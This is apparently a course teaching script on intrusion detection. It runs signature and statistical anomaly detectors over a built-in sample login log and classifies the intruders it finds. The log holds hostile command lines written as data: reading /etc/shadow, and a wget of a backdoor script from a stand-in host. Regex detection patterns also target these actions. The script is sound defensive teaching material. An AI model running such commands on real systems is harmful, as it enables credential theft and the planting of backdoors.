# Course: CSC327 Cryptography
# Unit 7: Intrusion, intruders and Intrusion Detection Systems
# Runs a rule-based (signature/misuse) detector and a statistical anomaly
# detector (per-user login profile, mean + 3 standard deviations) over a
# built-in authentication log, and classifies the intruders found.
# Run: python3 crypto_intrusion_detection.py

import re
import statistics
from collections import Counter, defaultdict

LOG = """\
09:01 login ok   user=ram   ip=10.0.0.4  files=12
09:05 login ok   user=sita  ip=10.0.0.7  files=9
09:10 login fail user=root  ip=45.33.1.9
09:10 login fail user=root  ip=45.33.1.9
09:11 login fail user=root  ip=45.33.1.9
09:11 login fail user=admin ip=45.33.1.9
09:11 login fail user=test  ip=45.33.1.9
09:20 login ok   user=ram   ip=10.0.0.4  files=14
09:30 cmd   user=hari  ip=10.0.0.9  cmd=cat /etc/shadow
10:02 login ok   user=sita  ip=10.0.0.7  files=11
10:15 login ok   user=ram   ip=10.0.0.4  files=10
11:00 login ok   user=ram   ip=10.0.0.4  files=13
11:40 login ok   user=sita  ip=10.0.0.7  files=8
02:13 login ok   user=ram   ip=91.200.8.1 files=420
03:00 cmd   user=gita  ip=10.0.0.12 cmd=wget http://x.example/backdoor.sh
"""

TRAINING_LINES = 13          # lines 1-13 are treated as the training period

SIGNATURES = [
    ("access to password file", re.compile(r"cmd=.*(/etc/shadow|/etc/passwd)")),
    ("download of a script", re.compile(r"cmd=wget .*\.sh")),
]


def parse(line):
    time, kind, *rest = line.split()
    rec = {"time": time, "kind": kind}
    for token in rest:
        if "=" in token:
            k, v = token.split("=", 1)
            rec[k] = v
        else:
            rec["status"] = token
    rec["cmd"] = line.split("cmd=", 1)[1] if "cmd=" in line else ""
    return rec


def main():
    lines = LOG.strip().splitlines()
    records = [parse(x) for x in lines]

    print("Signature (misuse) detection:")
    for line in lines:
        for name, pattern in SIGNATURES:
            if pattern.search(line):
                print(f"  ALERT {name:26} | {line}")
    fails = Counter(r["ip"] for r in records if r.get("status") == "fail")
    for ip, n in fails.items():
        if n >= 3:
            print(f"  ALERT brute-force guessing ({n} failures) from {ip}")

    print("\nAnomaly detection (profile learnt from the known-clean first part of the log):")
    training, testing = records[:TRAINING_LINES], records[TRAINING_LINES:]
    history = defaultdict(list)
    for r in training:
        if r.get("status") == "ok":
            history[r["user"]].append(int(r["files"]))
    for user, files in history.items():
        print(f"  profile {user:5}: files per session mean {statistics.mean(files):.1f},"
              f" sd {statistics.stdev(files):.1f}")
    for r in testing:
        if r.get("status") != "ok" or len(history[r["user"]]) < 2:
            continue
        mu, sd = statistics.mean(history[r["user"]]), statistics.stdev(history[r["user"]])
        hour = int(r["time"][:2])
        reasons = []
        if int(r["files"]) > mu + 3 * sd:
            reasons.append(f"files={r['files']} > mean {mu:.1f} + 3*sd {sd:.1f}")
        if hour < 7:
            reasons.append("login outside working hours")
        if not r["ip"].startswith("10."):
            reasons.append(f"unusual source {r['ip']}")
        if reasons:
            print(f"  ANOMALY user={r['user']} at {r['time']}: " + "; ".join(reasons))

    print("\nLikely intruder classes (Anderson):")
    print("  45.33.1.9  -> masquerader attempt (outsider guessing passwords)")
    print("  hari       -> misfeasor (insider misusing privileges)")
    print("  ram @02:13 -> masquerader using stolen credentials (anomaly only)")
    print("  gita       -> possible clandestine user installing a backdoor")


if __name__ == "__main__":
    main()
